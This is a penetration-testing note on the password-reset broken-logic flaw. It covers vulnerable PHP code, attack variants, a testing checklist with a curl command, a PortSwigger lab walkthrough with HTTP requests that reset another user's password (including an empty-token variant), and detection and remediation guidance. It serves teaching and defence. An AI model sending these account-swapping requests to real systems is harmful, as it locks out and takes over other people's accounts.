# Password Reset – Broken Logic

The token is real, unguessable, single-use and correctly issued. It just does not say *which account it resets* — the final request names the target, and the attacker writes that request.

> [!warning] Authorised use only
> This resets another user's password, immediately and irreversibly, locking them out of their own account. There is no read-only version of the test: proving it means changing someone's credential. Use accounts you created, and on a real engagement establish the flaw against a second account you control rather than a live user.

---

## Overview

This is the token-**binding** failure from [[Password-Reset]], and it is worth studying because everything people usually worry about is done correctly:

| Property | Status |
| --- | --- |
| Token entropy | Fine — long and random |
| Token storage | Fine |
| Token lifetime | Fine — expires |
| Single-use | Fine |
| **Token → account binding** | **Missing** |

The application validates that the token exists and has not expired, then resets the password of whichever account the request names:

```php
// VULNERABLE — the token is checked, then ignored.
$token = Token::findValid($_POST['token']);
if ($token) {
    User::findByName($_POST['username'])          // ← attacker-controlled
        ->setPassword($_POST['new-password']);
}
```

The missing line is the join: `if ($token->user_id !== $user->id) deny();`. Better still, never accept a username at all and derive the account from the token — the target is already determined the moment the token is issued.

This is the same missing-join defect as [[2FA-broken-logic]], where a valid code is applied to the wrong account. Recognising the pattern — *a credential verified, then not checked against the identity it is being spent on* — transfers across workflows.

Classification: [CWE-640](https://cwe.mitre.org/data/definitions/640.html) *Weak Password Recovery Mechanism*, [CWE-639](https://cwe.mitre.org/data/definitions/639.html) *Authorization Bypass Through User-Controlled Key*. `WSTG-ATHN-09`; **A07:2021**.

---

## How It Works

### Why the username is in the request at all

It is usually a hidden form field, carried through the flow so the reset page can greet the user by name or so a stateless backend knows who it is dealing with. Once it is in the form it gets read on submission, and reading it feels natural — the developer sees a field the application itself put there and does not think of it as input.

### The variants

| Variant | The change |
| --- | --- |
| **Parameter swap** | Change `username` / `email` / `user_id` in the final request |
| **Token reuse** | Use your own valid token against another account |
| **Empty or omitted token** | Some handlers treat a missing token as "no check required" |
| **Token from a different account** | Request a reset for A, use the token to reset B |
| **Race** | Two finalisations against different accounts inside one token's window |

The empty-token case deserves a specific test — a handler written as `if (token_is_invalid($t)) deny()` where `token_is_invalid('')` returns false is a complete authentication bypass with no token needed at all.

### Why it evades review

The security review question is usually *"are the tokens strong?"* — and they are. Entropy, expiry and single-use all pass inspection. Nobody asks whether the token is checked against the account, because the token's existence implies a specific user so strongly that the assumption never surfaces.

---

## Finding It

**1. Complete a normal reset on your own account and capture every request.** Pay particular attention to the *final* submission and every field it carries.

**2. Identify the account identifier in that request.** `username`, `email`, `user_id`, or an identifier tucked into a JSON body or hidden field.

**3. Repeat the flow with your own token and a second account you control** as the target:

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -d "token=$MY_VALID_TOKEN&username=$MY_SECOND_ACCOUNT&new-password=Sup3rNewPass!" \
  https://target.example.com/forgot-password
```

Using a second account you own establishes the vulnerability without touching anyone else — do this before considering any other target.

**4. Test the empty and omitted token.** Send `token=` and then remove the parameter entirely.

**5. Test reuse.** Does the token still work after a successful reset? Does an older token still work after a newer one was issued?

**6. Test the race.** Two finalisations for different accounts in parallel within one token's validity.

**7. Check what the reset invalidates.** If existing sessions survive, an attacker's session outlives the victim's recovery.

> [!important] The two-accounts rule
> Every test here is doable with two accounts you created. If your scope only covers one account, you can still establish the shape by observing whether the final request accepts an identifier at all — but the confirmed finding needs the second account, and it is worth asking for at scoping.

---

## Exploitation

### Lab walkthrough — PortSwigger `password-reset-broken-logic`

**Credentials:** `wiener:peter`; **Target:** `carlos` — **Goal:** log in as Carlos.

1. Request a password reset for your own account, `wiener`, and open the email in the exploit server's client.
2. Follow the link, set a new password, and capture the final submission:

   ```http
   POST /forgot-password?temp-forgot-password-token=REDACTED HTTP/2
   Host: target-lab.web-security-academy.net
   Content-Type: application/x-www-form-urlencoded

   temp-forgot-password-token=REDACTED&username=wiener&new-password-1=abc&new-password-2=abc
   ```

   Note that the token appears twice — in the query string and the body — and that `username` is a plain form field.

3. Request a **fresh** reset for `wiener` and capture the new token without using it.
4. In Repeater, submit the final request with that token and the username changed:

   ```http
   POST /forgot-password?temp-forgot-password-token=REDACTED HTTP/2
   Host: target-lab.web-security-academy.net
   Content-Type: application/x-www-form-urlencoded

   temp-forgot-password-token=REDACTED&username=carlos&new-password-1=Pwn3d!&new-password-2=Pwn3d!
   ```

5. The request succeeds. Carlos's password is now `Pwn3d!`.
6. Log in as `carlos` to solve the lab.

Lab: <https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic>

> [!note]
> The lab also accepts an **empty** token value, which is worth reproducing separately: submit the form with `temp-forgot-password-token=` and `username=carlos`. Where that works, no reset request is needed at all and the flaw is a direct unauthenticated takeover of any named account.

---

## Impact

- **Takeover of any named account**, administrators included, needing only a reset token for an account the attacker already controls.
- **Bypasses every login control** — password strength, rate limiting, lockout and, usually, MFA.
- **Immediate and destructive.** The victim's password is changed, locking them out and forcing a support interaction.
- **Trivially repeatable.** One token can be spent on one account, but obtaining another is free.
- **Unauthenticated where the empty-token variant works**, which raises it from serious to critical.

---

## Detection

> [!note]
> The token presented really is valid, so the reset succeeds cleanly and nothing in the application errors. This is only detectable if the reset audit trail records **two identities** — who the token was issued to, and whose password actually changed. Most implementations log only the second, which is precisely why this flaw goes unseen in production.

- **Token-holder vs. reset target.** Resolve the token server-side to the account it was issued for, and log that alongside the account whose credential was actually rotated. A mismatch is deterministic evidence with no false positives. It is also the same comparison that fixes the bug — so instrument it first, keep the mismatch counter after remediation, and treat any non-zero value as someone actively probing.

- **Delivery recipient vs. account owner.** Your mail or SMS gateway log shows the reset link went to `attacker@example.com`; the account-change log shows `administrator`'s password was rotated. Join reset-message recipient against the owner-of-record of the changed account. Divergence is the attack, and this join works even when the application's own logging is inadequate.

- **Token replay and parameter mutation.** Log a hash of each reset token — never the token — at every presentation. The same token presented more than once, or presented with a different `username` / `email` / `user_id` body parameter than on its first presentation, is the attack in its raw form.

- **The probing shape.** An attacker locating the injection point requests a reset for their own account, then submits the final `POST` several times in quick succession with a changing identity parameter and a constant token, working through high-value names first (`admin`, `administrator`, `root`, an executive's address). Repeated finalisation attempts from one session with one token and a varying target is the clearest live signal available.

- **Post-condition sweep on privileged accounts.** Alert unconditionally on any credential change to an administrative account that has no matching, same-account reset-initiation record, or that originates from an IP, device or user-agent with no prior history for that account. This catches successful exploitation after the fact when the live rules missed it.

- **Race variant.** Two or more reset finalisations targeting *different* accounts from the same session or source inside a single token's validity window. This also catches the parallel-reset abuse noted in the testing checklist above.

**What this looks like in normal traffic.** Helpdesk-driven and administrative password rotations legitimately change an account other than the requester's, so if they share the self-service endpoint every support ticket becomes an alert — route them through a distinct administrative endpoint so they never enter the comparison at all. The recipient-vs-owner join also trips on shared or role mailboxes and on users with more than one registered address, so reconcile against all verified addresses for the account rather than the primary one alone.

---

## Remediation

### 1. Derive the account from the token — the fix that removes the class

The token resolves to exactly one `user_id`. Accept no account identifier from the client at the final step, and if one is present, ignore it:

```text
token → lookup → user_id → reset that user's password
(no username, email or user_id read from the request, ever)
```

### 2. Reject empty and malformed tokens explicitly

Fail closed. An absent, empty or unparseable token is a rejection, never a skipped check. Test this case specifically, because the "invalid means deny" logic frequently has a hole at the empty string.

### 3. Compare in constant time against a stored hash

Store `SHA-256(token)` and compare the hash. This also means a database read cannot hand an attacker live tokens.

### 4. Single-use, short-lived, superseded on reissue

Invalidate on successful use, on expiry, and when a newer token is issued for the same account.

### 5. Invalidate everything on success

All sessions, all remember-me tokens, all other reset tokens. Notify the owner with time and source, and offer a "this wasn't me" path.

### 6. Require MFA in the reset flow

Where the account has a second factor, the reset must satisfy it — otherwise reset is the MFA bypass.

### 7. Separate administrative resets from self-service

A distinct endpoint with its own policy and audit trail, so helpdesk activity never muddies the detection rule in (1).

### 8. Instrument the mismatch counter

Implement the token-holder versus reset-target comparison as a monitored metric. Post-fix it should be permanently zero.

---

## References

- [PortSwigger Web Security Academy — Password reset broken logic](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic)
- [OWASP WSTG — 4.4.9 Testing for Weak Password Change or Reset Functionalities (WSTG-ATHN-09)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/09-Testing_for_Weak_Password_Change_or_Reset_Functionalities)
- [OWASP Cheat Sheet — Forgot Password](https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html)
- [OWASP Top 10 2021 — A07 Identification and Authentication Failures](https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/)
- [CWE-640 — Weak Password Recovery Mechanism for Forgotten Password](https://cwe.mitre.org/data/definitions/640.html)
- [CWE-639 — Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html)
- [CWE-620 — Unverified Password Change](https://cwe.mitre.org/data/definitions/620.html)

---

## Related

- [[Password-Reset]] — the workflow and its five failure families.
- [[Password-Reset-Poisoning]] — the delivery-integrity failure.
- [[Password-Reset-Poisoning-via-middleware]] — the same, through a middleware-trusted header.
- [[2FA-broken-logic]] — the identical missing-join defect in the MFA workflow.
- [[User-ID-controlled-by-request-parameter]] — the access-control form of a client-supplied identifier.
- [[Password-brute-force-via-password-change]] — the authenticated sibling workflow.
- [[Testing-for-Weak-Security-Question-Answer]] — the identity-proof failure in the same flow.
- [[Authentication-Testing]] — the module model and the shared authentication log.
